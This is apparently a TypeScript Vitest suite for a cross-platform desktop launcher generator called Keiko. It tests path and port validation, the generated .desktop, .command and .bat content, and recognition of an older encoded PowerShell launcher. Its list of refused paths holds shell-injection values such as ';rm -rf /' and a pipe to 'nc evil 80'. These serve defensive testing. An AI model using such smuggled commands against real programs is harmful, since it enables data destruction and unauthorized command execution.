import { Buffer } from "node:buffer";
import { describe, expect, it } from "vitest";
import {
  launcherFor,
  legacyWindowsLauncherInvokesScript,
  linuxLauncher,
  macosLauncher,
  parseWindowsLauncherContent,
  windowsLauncher,
  validateExecPath,
  validatePort,
  LauncherError,
  MIN_PORT,
  MAX_PORT,
  shortcutNamesDataFolder,
} from "./launcher-platforms.js";

// Adversarial executable paths that MUST be refused. Each one targets a distinct
// shell-injection class. The test below iterates them individually so a regression on
// one character class fails its own sub-assertion (mutation-robust).
const ADVERSARIAL_EXEC_PATHS: readonly (readonly [string, string])[] = [
  ["/usr/local/bin/keiko;rm -rf /", "semicolon command separator"],
  ["/usr/local/bin/keiko && evil", "&& chained command"],
  ["/Users/me/My Keiko/bin/keiko", "ASCII space"],
  ["/usr/local/bin/keiko|nc evil 80", "pipe to network sink"],
  ["/usr/local/bin/keiko`whoami`", "command substitution backticks"],
  ["/usr/local/bin/keiko$(whoami)", "command substitution $()"],
  ["/usr/local/bin/keiko\nrm -rf /", "newline injection"],
  ["/usr/local/bin/keiko\rrm -rf /", "carriage return injection"],
  ["/usr/local/bin/'keiko'", "single quote"],
  ['/usr/local/bin/"keiko"', "double quote"],
  ["/usr/local/bin/keiko*", "glob asterisk"],
  ["/usr/local/bin/keiko?", "glob question mark"],
  ["/usr/local/bin/keiko>out", "stdout redirect"],
  ["/usr/local/bin/keiko<in", "stdin redirect"],
  ["/usr/local/bin/keiko#x", "hash"],
  ["/usr/local/bin/keiko!x", "history expansion bang"],
  ["/usr/local/bin/keiko&", "background ampersand"],
  ["~/bin/keiko", "tilde home expansion"],
  ["/usr/local/bin/keiko\t-x", "tab"],
  ["/usr/local/bin/keiko\x00x", "NUL byte"],
];

// Immutable historical command bytes from the launcher Keiko shipped before the trusted absolute
// PowerShell resolver was introduced. This is deliberately not derived from today's generator: an
// upgrade must keep recognizing this exact old artifact even if the current script later changes.
const PREVIOUSLY_SHIPPED_POWERSHELL_LINE =
  "@powershell.exe -NoLogo -NoProfile -NonInteractive -EncodedCommand " +
  "JABlAHgAZQA9AFsAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4ARQBuAGMAbwBkAGkAbgBnAF0AOgA6AFUAVABGADgALgBHAGUAdABTAHQAcgBpAG4AZwAoAFsAUwB5AHMAdABlAG0ALgBDAG8AbgB2AGUAcgB0AF0AOgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcAKAAkAGUAbgB2ADoASwBFAEkASwBPAF8ARQBYAEUAXwBCADYANAApACkAOwAkAGEAcgBnAHUAbQBlAG4AdABzAD0AQAAoACcAcwB0AGEAcgB0ACcALAAnAC0ALQBvAHAAZQBuACcAKQA7AGkAZgAoACQAZQBuAHYAOgBLAEUASQBLAE8AXwBQAE8AUgBUACkAewAkAGEAcgBnAHUAbQBlAG4AdABzACsAPQBAACgAJwAtAC0AcABvAHIAdAAnACwAJABlAG4AdgA6AEsARQBJAEsATwBfAFAATwBSAFQAKQB9ADsAUwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwAgAC0ARgBpAGwAZQBQAGEAdABoACAAJABlAHgAZQAgAC0AQQByAGcAdQBtAGUAbgB0AEwAaQBzAHQAIAAkAGEAcgBnAHUAbQBlAG4AdABzAA==";

function previouslyShippedWindowsLauncher(exe: string, port?: number): string {
  return [
    "@setlocal DisableDelayedExpansion",
    `@set "KEIKO_EXE_B64=${Buffer.from(exe, "utf8").toString("base64")}"`,
    `@set "KEIKO_PORT=${port === undefined ? "" : String(port)}"`,
    PREVIOUSLY_SHIPPED_POWERSHELL_LINE,
    "@endlocal",
    "",
  ].join("\r\n");
}

describe("validateExecPath", () => {
  it("accepts plain POSIX paths", () => {
    expect(validateExecPath("/usr/local/bin/keiko")).toBe("/usr/local/bin/keiko");
  });

  it("accepts a Windows-style backslash drive path", () => {
    expect(validateExecPath("C:\\Program\\keiko.exe")).toBe("C:\\Program\\keiko.exe");
  });

  it("accepts a scoped npm install path containing @", () => {
    const scopedPath = "/workspace/node_modules/@oscharko-dev/keiko/bin/keiko";
    expect(validateExecPath(scopedPath)).toBe(scopedPath);
  });

  it("rejects an empty path", () => {
    expect(() => validateExecPath("")).toThrow(LauncherError);
  });

  it("rejects an excessively long path", () => {
    const long = "/" + "a".repeat(4096);
    expect(() => validateExecPath(long)).toThrow(/exceeds 4096/);
  });

  for (const [bad, label] of ADVERSARIAL_EXEC_PATHS) {
    it(`refuses adversarial exec path (${label}): ${JSON.stringify(bad)}`, () => {
      // Adversarial inputs MUST be refused. If the allow-list regex is mutated to be
      // looser (e.g. accidentally adding ` ` or `;`), at least one of these sub-tests
      // will fail by class, surfacing the regression.
      let threw = false;
      try {
        validateExecPath(bad);
      } catch (e) {
        threw = true;
        expect(e).toBeInstanceOf(LauncherError);
        expect((e as LauncherError).code).toBe("EXEC_PATH_UNSAFE");
      }
      expect(threw).toBe(true);
    });
  }
});

describe("validatePort", () => {
  it("accepts the inclusive lower bound", () => {
    expect(validatePort(MIN_PORT)).toBe(MIN_PORT);
  });
  it("accepts the inclusive upper bound", () => {
    expect(validatePort(MAX_PORT)).toBe(MAX_PORT);
  });
  it("rejects below 1024", () => {
    expect(() => validatePort(80)).toThrow(LauncherError);
    expect(() => validatePort(1023)).toThrow(LauncherError);
  });
  it("rejects above 65535", () => {
    expect(() => validatePort(65536)).toThrow(LauncherError);
    expect(() => validatePort(70000)).toThrow(LauncherError);
  });
  it("rejects non-integers", () => {
    expect(() => validatePort(3000.5)).toThrow(LauncherError);
    expect(() => validatePort(Number.NaN)).toThrow(LauncherError);
  });
});

describe("linuxLauncher", () => {
  it("installs under ~/.local/share/applications", () => {
    expect(linuxLauncher.installDirFor("/home/u")).toBe("/home/u/.local/share/applications");
  });
  it("uses 0o644 file mode", () => {
    expect(linuxLauncher.fileMode).toBe(0o644);
  });
  it("uses keiko.desktop filename", () => {
    expect(linuxLauncher.safeFileName()).toBe("keiko.desktop");
  });
  it("matches the golden .desktop content with no port", () => {
    expect(linuxLauncher.generateContent({ exe: "/usr/local/bin/keiko", port: undefined })).toBe(
      [
        "[Desktop Entry]",
        "Type=Application",
        "Name=Keiko",
        "Comment=Keiko local developer-assist workspace",
        "Exec=/usr/local/bin/keiko start --open",
        "Terminal=false",
        "Categories=Development;",
        "StartupNotify=true",
        "",
      ].join("\n"),
    );
  });
  it("bakes a validated port into the Exec line", () => {
    const content = linuxLauncher.generateContent({
      exe: "/usr/local/bin/keiko",
      port: 3000,
    });
    expect(content).toContain("Exec=/usr/local/bin/keiko start --open --port 3000");
  });
  it("refuses an unsafe exec path", () => {
    expect(() => linuxLauncher.generateContent({ exe: "/bin/keiko;rm", port: undefined })).toThrow(
      LauncherError,
    );
  });
  it("refuses an out-of-range port", () => {
    expect(() => linuxLauncher.generateContent({ exe: "/usr/local/bin/keiko", port: 22 })).toThrow(
      LauncherError,
    );
  });
});

describe("macosLauncher", () => {
  it("uses the supplied Node executable to start a bundled CLI script", () => {
    const content = macosLauncher.generateContent({
      exe: "/Applications/Keiko.app/Contents/Resources/runtime/bin/node",
      cliEntry: "/Applications/Keiko.app/Contents/Resources/dist/cli/index.js",
      port: undefined,
      location: "safe_location-N7",
    });
    expect(content).toContain(
      "exec /Applications/Keiko.app/Contents/Resources/runtime/bin/node -- /Applications/Keiko.app/Contents/Resources/dist/cli/index.js start --open --shortcut-location safe_location-N7",
    );
  });

  it("installs under ~/Applications", () => {
    expect(macosLauncher.installDirFor("/Users/u")).toBe("/Users/u/Applications");
  });
  it("uses 0o755 file mode", () => {
    expect(macosLauncher.fileMode).toBe(0o755);
  });
  it("uses 'Keiko Launcher.command' filename", () => {
    expect(macosLauncher.safeFileName()).toBe("Keiko Launcher.command");
  });
  it("generates a bash script with bang line, set -euo pipefail, and exec", () => {
    const content = macosLauncher.generateContent({
      exe: "/usr/local/bin/keiko",
      port: undefined,
    });
    expect(content.startsWith("#!/usr/bin/env bash\n")).toBe(true);
    expect(content).toContain("set -euo pipefail");
    expect(content).toContain("exec /usr/local/bin/keiko start --open");
    expect(content.endsWith("\n")).toBe(true);
  });
  it("includes the port flag when given", () => {
    expect(macosLauncher.generateContent({ exe: "/usr/local/bin/keiko", port: 4000 })).toContain(
      "exec /usr/local/bin/keiko start --open --port 4000",
    );
  });
  it("refuses an unsafe exec path", () => {
    expect(() =>
      macosLauncher.generateContent({ exe: "/Users/me/My Keiko/bin/keiko", port: undefined }),
    ).toThrow(LauncherError);
  });
});

describe("windowsLauncher", () => {
  const powerShellPath = String.raw`D:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`;
  const parseOptions = { resolveTrustedWindowsPowerShell: (): string => powerShellPath };

  it("recognizes the previously shipped encoded script shortcut and leaves legacy executables usable", () => {
    const script = previouslyShippedWindowsLauncher(String.raw`C:\Spaced npm\cli\index.JS`);
    const executable = previouslyShippedWindowsLauncher(String.raw`C:\Spaced Keiko\keiko.exe`);
    expect(legacyWindowsLauncherInvokesScript(script)).toBe(true);
    expect(legacyWindowsLauncherInvokesScript(executable)).toBe(false);
    expect(legacyWindowsLauncherInvokesScript(script.replace("@endlocal", "@rem modified"))).toBe(
      false,
    );
  });

  it("passes the location as a literal argument in the plain npm Start Menu command", () => {
    const content = windowsLauncher.generateContent({
      exe: String.raw`C:\node\node.exe`,
      cliEntry: String.raw`C:\npm\keiko\dist\cli\index.js`,
      location: "safe_location-N7",
      port: 3290,
    });
    expect(content).toBe(
      '@start "" C:\\node\\node.exe -- C:\\npm\\keiko\\dist\\cli\\index.js start --open --port 3290 --shortcut-location safe_location-N7\r\n',
    );
    expect(shortcutNamesDataFolder(content)).toBe(true);
    expect(legacyWindowsLauncherInvokesScript(content)).toBe(false);
    expect(parseWindowsLauncherContent(content, parseOptions)).toBeUndefined();
  });

  it("keeps a spaced npm script out of batch syntax and runs it through the checked Node executable", () => {
    const exe = String.raw`C:\Program Files\nodejs\node.exe`;
    const cliEntry = String.raw`C:\Users\Grüße % ' profile\npm\keiko\dist\cli\index.js`;
    const content = windowsLauncher.generateContent({
      exe,
      cliEntry,
      location: "safe_location-N7",
      port: undefined,
      windowsPowerShellPath: powerShellPath,
    });
    expect(content).not.toContain(cliEntry);
    expect(content).toContain(`@set "KEIKO_CLI_B64=${Buffer.from(cliEntry).toString("base64")}"`);
    expect(content).toContain('@set "KEIKO_SHORTCUT_LOCATION=safe_location-N7"');
    expect(content).toContain(
      `@"${powerShellPath}" -NoLogo -NoProfile -NonInteractive -EncodedCommand `,
    );
    expect(shortcutNamesDataFolder(content)).toBe(true);
    expect(parseWindowsLauncherContent(content, parseOptions)).toBeUndefined();
  });

  it("refuses a bound Windows shortcut when its script path fails the program path check", () => {
    expect(() =>
      windowsLauncher.generateContent({
        exe: String.raw`C:\node\node.exe`,
        cliEntry: 'C:\\bad"folder\\index.js',
        location: "safe_location-N7",
        port: undefined,
        windowsPowerShellPath: powerShellPath,
      }),
    ).toThrow(/quote or control character/u);
  });
  it("installs under %APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs", () => {
    expect(windowsLauncher.installDirFor("C:\\Users\\me")).toBe(
      "C:\\Users\\me\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs",
    );
  });
  it("uses Keiko.bat filename", () => {
    expect(windowsLauncher.safeFileName()).toBe("Keiko.bat");
  });
  it("generates the `.bat` fallback content with CRLF", () => {
    expect(windowsLauncher.generateContent({ exe: "C:\\Tools\\keiko.exe", port: undefined })).toBe(
      '@start "" C:\\Tools\\keiko.exe start --open\r\n',
    );
  });
  it("includes the port flag when given", () => {
    expect(windowsLauncher.generateContent({ exe: "C:\\Tools\\keiko.exe", port: 5000 })).toBe(
      '@start "" C:\\Tools\\keiko.exe start --open --port 5000\r\n',
    );
  });
  it("encodes and round-trips Unicode and cmd metacharacters through ASCII-only content", () => {
    const exe = "C:\\Users\\José\\Kéiko & 100% ! ^ (Programs)\\Keiko.exe";
    const content = windowsLauncher.generateContent({
      exe,
      port: undefined,
      windowsPowerShellPath: powerShellPath,
    });

    expect(content).toContain(
      `@"${powerShellPath}" -NoLogo -NoProfile -NonInteractive -EncodedCommand `,
    );
    expect(content).not.toContain(exe);
    expect(Array.from(content).every((character) => character.charCodeAt(0) <= 0x7f)).toBe(true);
    expect(parseWindowsLauncherContent(content)).toBeUndefined();
    expect(parseWindowsLauncherContent(content, parseOptions)).toBe(exe);
  });
  it("accepts the 4096-character Windows path boundary and rejects empty or longer paths", () => {
    const boundary = `C:\\${"a".repeat(4093)}`;
    expect(windowsLauncher.generateContent({ exe: boundary, port: undefined })).toContain("@start");
    expect(() => windowsLauncher.generateContent({ exe: "", port: undefined })).toThrow(
      "resolved executable path is empty",
    );
    expect(() => windowsLauncher.generateContent({ exe: `${boundary}a`, port: undefined })).toThrow(
      "exceeds 4096",
    );
  });
  it("rejects malformed encoded executable and port fields", () => {
    const generated = windowsLauncher.generateContent({
      exe: "C:\\Program Files\\Keiko\\keiko.exe",
      port: 5000,
      windowsPowerShellPath: powerShellPath,
    });
    expect(
      parseWindowsLauncherContent(
        generated.replace(/KEIKO_EXE_B64=[^"]+/u, "KEIKO_EXE_B64=%"),
        parseOptions,
      ),
    ).toBeUndefined();
    expect(
      parseWindowsLauncherContent(
        generated.replace("KEIKO_PORT=5000", "KEIKO_PORT=80"),
        parseOptions,
      ),
    ).toBeUndefined();
  });
  it.each(['C:\\bad"path\\keiko.exe', "C:\\bad\npath\\keiko.exe"])(
    "refuses a Windows exec path that cannot be quoted safely: %s",
    (exe) => {
      expect(() => windowsLauncher.generateContent({ exe, port: undefined })).toThrow(
        LauncherError,
      );
    },
  );
  it("rejects modified encoded registration content", () => {
    const generated = windowsLauncher.generateContent({
      exe: "C:\\Program Files\\100% Keiko\\keiko.exe",
      port: 5000,
      windowsPowerShellPath: powerShellPath,
    });
    expect(parseWindowsLauncherContent(generated, parseOptions)).toBe(
      "C:\\Program Files\\100% Keiko\\keiko.exe",
    );
    expect(
      parseWindowsLauncherContent(`${generated.slice(0, -3)}A\r\n`, parseOptions),
    ).toBeUndefined();
  });

  it("rejects a foreign absolute PowerShell path that differs from the trusted resolver", () => {
    const exe = "C:\\Program Files\\Keiko\\keiko.exe";
    const foreignPowerShell = String.raw`C:\attacker\System32\WindowsPowerShell\v1.0\powershell.exe`;
    const content = windowsLauncher.generateContent({
      exe,
      port: undefined,
      windowsPowerShellPath: foreignPowerShell,
    });

    expect(
      parseWindowsLauncherContent(content, {
        resolveTrustedWindowsPowerShell: () => powerShellPath,
      }),
    ).toBeUndefined();
  });

  it("recognizes the exact previously shipped @powershell.exe encoded launcher", () => {
    const exe = "C:\\Program Files\\Keiko\\keiko.exe";
    const content = previouslyShippedWindowsLauncher(exe);

    expect(parseWindowsLauncherContent(content)).toBe(exe);
    expect(
      parseWindowsLauncherContent(content.replace("@powershell.exe", "@foreign-powershell.exe")),
    ).toBeUndefined();
  });

  it("fails closed instead of emitting a runtime SystemRoot expansion", () => {
    expect(() =>
      windowsLauncher.generateContent({
        exe: "C:\\Program Files\\Keiko\\keiko.exe",
        port: undefined,
      }),
    ).toThrow("identity-validated absolute PowerShell path");
  });
});

describe("launcherFor", () => {
  it("returns the linux launcher", () => {
    expect(launcherFor("linux")).toBe(linuxLauncher);
  });
  it("returns the macos launcher", () => {
    expect(launcherFor("darwin")).toBe(macosLauncher);
  });
  it("returns the windows launcher", () => {
    expect(launcherFor("win32")).toBe(windowsLauncher);
  });
  it("rejects an unknown platform", () => {
    // `freebsd` is a valid `NodeJS.Platform` token but deliberately absent from the
    // launcher REGISTRY (we ship linux/darwin/win32 only). No cast is needed — the
    // value is type-correct; the refusal is a runtime check.
    expect(() => launcherFor("freebsd")).toThrow(LauncherError);
  });
});
